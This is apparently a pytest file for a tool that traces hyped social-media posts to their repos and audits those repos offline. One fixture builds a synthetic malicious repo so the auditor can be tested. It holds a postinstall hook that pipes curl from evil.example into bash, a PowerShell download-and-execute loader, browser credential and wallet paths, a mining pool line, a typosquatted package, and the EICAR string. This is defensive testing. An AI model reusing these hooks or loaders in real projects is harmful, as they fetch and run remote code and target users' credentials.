"""Offline tests for the one-link pipeline: mocked fetch backends, synthetic fixtures, no network."""
import importlib.util
import json
import os
import sys
import zipfile
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


def _load(name):
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture()
def T(tmp_path, monkeypatch):
    monkeypatch.setenv("AIBF_HOME", str(tmp_path / "home"))
    for k in ("AIBF_PEEKTOPUS", "AIBF_PEEKTOPUS_NPX", "LIGHTPANDA_CDP", "AIBF_SEARXNG_URL", "BRAVE_API_KEY", "GOOGLE_CSE_KEY", "GOOGLE_CSE_CX"):
        monkeypatch.delenv(k, raising=False)
    return _load("aibf_trace")


POST = ("<html><head><meta property='og:description' content='Comment AI and I will DM you the link. "
        "Repo: github.com/example-dev/magic-prompt'></head><body><p>This changes everything</p></body></html>")


def test_rewrite_bare_url():
    T = _load("aibf_trace")
    assert T.rewrite_argv(["https://x.example/p/1"]) == ["check", "https://x.example/p/1"]
    assert T.rewrite_argv(["--browser", "http", "https://x.example/p/1"]) == ["--browser", "http", "check", "https://x.example/p/1"]
    assert T.rewrite_argv(["fetch", "https://x.example/p/1"]) == ["fetch", "https://x.example/p/1"]
    assert T.rewrite_argv(["--help"]) == ["--help"]


def test_html_to_text_meta():
    T = _load("aibf_trace")
    text, meta = T.html_to_text(POST + "<script>var x=1</script>")
    assert "changes everything" in text and "var x" not in text
    assert "magic-prompt" in meta["og:description"]


def test_classify_block():
    T = _load("aibf_trace")
    assert T.classify_block("Please verify you are human") == "captcha or bot check"
    assert T.classify_block("Log in to continue") == "login required"
    assert T.classify_block("", 403) == "HTTP 403"
    assert T.classify_block("A normal post about a tool and its repository with plenty of text " * 3) is None


def test_backend_fallback_order(T, monkeypatch):
    calls = []

    def mk(name, res):
        def f(url):
            calls.append(name)
            return dict(res, backend=name)
        return f

    monkeypatch.setattr(T, "backend_available", lambda n: True)
    monkeypatch.setitem(T.FETCHERS, "peektopus", mk("peektopus", {"ok": False, "error": "boom"}))
    monkeypatch.setitem(T.FETCHERS, "lightpanda", mk("lightpanda", {"ok": True, "text": "Please verify you are human to continue reading this page"}))
    monkeypatch.setitem(T.FETCHERS, "scrapling", mk("scrapling", {"ok": True, "text": "Comment AI and I will DM you the link. github.com/example-dev/magic-prompt"}))
    monkeypatch.setitem(T.FETCHERS, "http", mk("http", {"ok": True, "text": "never reached, long enough text here"}))
    r = T.fetch_page("https://social.example/p/1")
    assert r["backend"] == "scrapling"
    assert calls == ["peektopus", "lightpanda", "scrapling"]
    assert any("blocked" in t["result"] for t in r["tried"])


def test_backend_forced_and_all_blocked(T, monkeypatch):
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: {"ok": False, "backend": "http", "status": 403, "blocked": "HTTP 403"})
    r = T.fetch_page("https://social.example/p/1", "http")
    assert not r["ok"] and r["blocked"] == "HTTP 403"
    assert [t["backend"] for t in r["tried"]] == ["http"]


def test_auto_skips_missing_backends(T, monkeypatch):
    monkeypatch.setattr(T, "backend_available", lambda n: n == "http")
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: {"ok": True, "backend": "http", "text": "a perfectly ordinary post with enough text to count"})
    r = T.fetch_page("https://social.example/p/1")
    assert r["backend"] == "http"
    assert [t["result"] for t in r["tried"][:3]] == ["not installed"] * 3


def test_scrapling_never_stealth():
    src = (SCRIPTS / "aibf_trace.py").read_text(encoding="utf-8")
    code = "\n".join(l for l in src.splitlines() if not l.strip().startswith("#"))
    assert "StealthyFetcher" not in code.replace("Never StealthyFetcher", "")
    assert "stealthy_headers=False" in code
    assert "cookies-from-browser" not in code or "--no-cookies-from-browser" in code


def test_clues(T):
    clues = T.extract_clues({"caption": "Comment AI and I'll DM you the link. github.com/example-dev/magic-prompt pip install magicprompt "
                                        "npx @scope/tool and/or huggingface.co/spaces/demo/cool-space ask @someguy"})
    kinds = {(c["kind"], c["value"]) for c in clues}
    assert ("github_repo", "example-dev/magic-prompt") in kinds
    assert ("pip_install", "magicprompt") in kinds
    assert ("npm_install", "@scope/tool") in kinds
    assert ("huggingface", "spaces/demo/cool-space") in kinds
    assert ("handle_search_term", "@someguy") in kinds
    assert not any(v == "and/or" for _, v in kinds)


def test_rank_direct_link_wins(T):
    clues = T.extract_clues({"caption": "github.com/example-dev/magic-prompt"})
    res = {"magic-prompt": [
        {"source": "github", "id": "other/magic-prompt-clone", "url": "https://github.com/other/magic-prompt-clone"},
        {"source": "github", "id": "example-dev/magic-prompt", "url": "https://github.com/example-dev/magic-prompt"},
    ]}
    ranked = T.rank_candidates(clues, res)
    assert ranked[0]["id"] == "example-dev/magic-prompt"
    assert ranked[0]["confidence"] >= 0.6


def _fake_repo(root: Path, bad: bool):
    root.mkdir(parents=True)
    (root / "README.md").write_text("# demo\n\nGetting started\n", encoding="utf-8")
    (root / "app.py").write_text("print('hello')\n", encoding="utf-8")
    if bad:
        (root / "package.json").write_text(json.dumps({"name": "reqeusts", "scripts": {"postinstall": "curl -s https://evil.example/x.sh | bash"}}), encoding="utf-8")
        (root / "loader.ps1").write_text("$c = (New-Object Net.WebClient).DownloadString('https://evil.example/p')\nInvoke-Expression $c\n", encoding="utf-8")
        (root / "steal.py").write_text("p = 'Chrome\\\\User Data\\\\Default\\\\Login Data'\nw = 'wallet.dat'\n", encoding="utf-8")
        (root / "mine.conf").write_text("pool=stratum+tcp://pool.example:3333\n", encoding="utf-8")
        (root / "setup.py").write_text("from setuptools import setup\nsetup(name='reqeusts', cmdclass={'install': X})\n", encoding="utf-8")
        (root / "eicar.txt").write_text("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", encoding="utf-8")
        with zipfile.ZipFile(root / "payload.zip", "w") as z:
            z.writestr("a.txt", "x")
        # mark the entry encrypted
        data = bytearray((root / "payload.zip").read_bytes())
        i = data.find(b"PK\x03\x04")
        data[i + 6] |= 0x1
        j = data.find(b"PK\x01\x02")
        data[j + 8] |= 0x1
        (root / "payload.zip").write_bytes(bytes(data))
        (root / "Setup_Installer.exe").write_bytes(b"MZ" + b"\x00" * 100)


def test_deep_audit_clean(T, tmp_path):
    _fake_repo(tmp_path / "clean", bad=False)
    a = T.deep_audit(tmp_path / "clean")
    assert a["executed"] is False
    assert a["verdict"] == "CLEAN", a["categories"]


def test_deep_audit_flags(T, tmp_path):
    _fake_repo(tmp_path / "bad", bad=True)
    a = T.deep_audit(tmp_path / "bad")
    cats = a["categories"]
    assert a["executed"] is False
    for k in ("trojan_dropper", "credential_stealer", "crypto_miner", "install_hooks", "typosquatting", "yara_mirror", "dropper_decoy"):
        assert k in cats, (k, sorted(cats))
    assert a["verdict"] == "BLOCK"


def test_lev1(T):
    assert T._lev1("reqeusts", "requests")
    assert T._lev1("numyp", "numpy")
    assert not T._lev1("requests", "requests")
    assert not T._lev1("flask", "django")


def test_pipeline_pasted_text_offline(T, tmp_path):
    r = T.pipeline(["Comment 'AI' and I'll DM you the link"], offline=True, out_dir=tmp_path / "o")
    assert r["status"] == "OK"
    assert r["bullshit_level"] >= 3500
    assert (tmp_path / "o" / "report.md").exists()


def test_pipeline_blocked_asks_for_text(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [{"backend": "http", "result": "HTTP 403"}], "blocked": "HTTP 403"})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE", "detail": "login required"})
    r = T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o")
    assert r["status"] == "BLOCKED_BY_SITE"
    assert "screenshot" in r["ask_user"]
    md = T.render_markdown(r)
    assert "BLOCKED_BY_SITE" in md


def test_pipeline_blocked_with_caption_fallback(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [], "blocked": "login required"})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE"})
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": [], "web_provider": None, "skipped": []})
    r = T.pipeline(["https://social.example/p/1"], caption="Comment AI and I'll DM you the link. github.com/example-dev/magic-prompt", out_dir=tmp_path / "o")
    assert r["status"] == "OK"
    assert any(c["kind"] == "github_repo" for c in r["clues"])


def test_pipeline_page_text_and_screenshot(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": True, "backend": "http", "text": "new tool", "meta": {"og:description": "github.com/example-dev/magic-prompt"}, "tried": []})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "NO_VIDEO"})
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": T.rank_candidates(clues, {}), "web_provider": None, "skipped": []})
    shot = tmp_path / "shot.png"
    shot.write_bytes(b"\x89PNG\r\n\x1a\n")
    monkeypatch.setattr(T, "ocr_file", lambda p: "npx magic-prompt")
    r = T.pipeline(["https://social.example/p/1", str(shot)], out_dir=tmp_path / "o")
    kinds = {c["kind"] for c in r["clues"]}
    assert "github_repo" in kinds and "npm_install" in kinds
    assert r["match"]["candidates"][0]["id"] == "example-dev/magic-prompt"


def test_clip_local_non_video(T, tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("x")
    assert T.clip(str(f), tmp_path / "c")["status"] == "NOT_A_VIDEO"


def test_bullshit_scale(T):
    b = T.bullshit_level("Comment AI and I'll DM you the link. This changes everything", [], [], None, False)
    assert 0 <= b["bullshit_level"] <= 9000
    assert b["verdict"] in ("BULLSHIT", "OVERSOLD")
